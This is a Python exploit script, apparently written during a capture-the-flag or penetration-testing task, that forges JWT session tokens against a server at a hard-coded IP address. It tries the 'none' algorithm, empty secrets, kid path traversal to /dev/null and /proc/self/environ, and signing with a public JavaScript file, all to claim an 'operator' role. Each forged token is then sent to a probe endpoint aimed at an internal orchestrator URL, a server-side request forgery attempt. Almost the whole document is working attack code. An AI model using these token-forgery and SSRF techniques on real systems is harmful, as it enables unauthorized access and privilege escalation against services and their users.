import base64, hmac, hashlib, json, time, urllib.request, urllib.error, sys

B = "http://20.207.193.56:8796"

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def make(header, payload, secret: bytes, sign=True):
    h = b64u(json.dumps(header, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    signing = f"{h}.{p}".encode()
    sig = b64u(hmac.new(secret, signing, hashlib.sha256).digest()) if sign else ""
    return f"{h}.{p}.{sig}"

def probe(token, url="http://orchestrator:9000/health"):
    req = urllib.request.Request(B + "/api/probe", data=json.dumps({"url": url}).encode(),
        headers={"Content-Type": "application/json", "Cookie": f"ct_session={token}"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode(errors="replace")[:300]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")[:300]
    except Exception as e:
        return -1, str(e)[:200]

payload = {"email": "agent72@example.com", "role": "operator", "exp": int(time.time()) + 3600}
cases = [
    ("devnull-empty", {"alg": "HS256", "typ": "JWT", "kid": "../../../../dev/null"}, b""),
    ("devnull-empty2", {"alg": "HS256", "typ": "JWT", "kid": "/dev/null"}, b""),
    ("none-alg", {"alg": "none", "typ": "JWT", "kid": "default"}, None),
    ("kid-admin-empty", {"alg": "HS256", "typ": "JWT", "kid": "admin"}, b""),
    ("kid-ops-empty", {"alg": "HS256", "typ": "JWT", "kid": "ops"}, b""),
    ("kid-default-empty", {"alg": "HS256", "typ": "JWT", "kid": "default"}, b""),
    ("kid-traversal-proc-env", {"alg": "HS256", "typ": "JWT", "kid": "../../../../proc/self/environ"}, b"x"),
    ("kid-traversal-appjs", {"alg": "HS256", "typ": "JWT", "kid": "../../static/app.js"}, None),
]
for name, hdr, sec in cases:
    if sec is None and hdr["alg"] == "none":
        tok = make(hdr, payload, b"", sign=False)
    elif sec is None:
        # sign with contents of static/app.js
        import urllib.request as u
        sec = u.urlopen(B + "/static/app.js", timeout=10).read()
        tok = make(hdr, payload, sec)
    else:
        tok = make(hdr, payload, sec)
    st, body = probe(tok)
    print(f"{name}: {st} {body[:160]}")
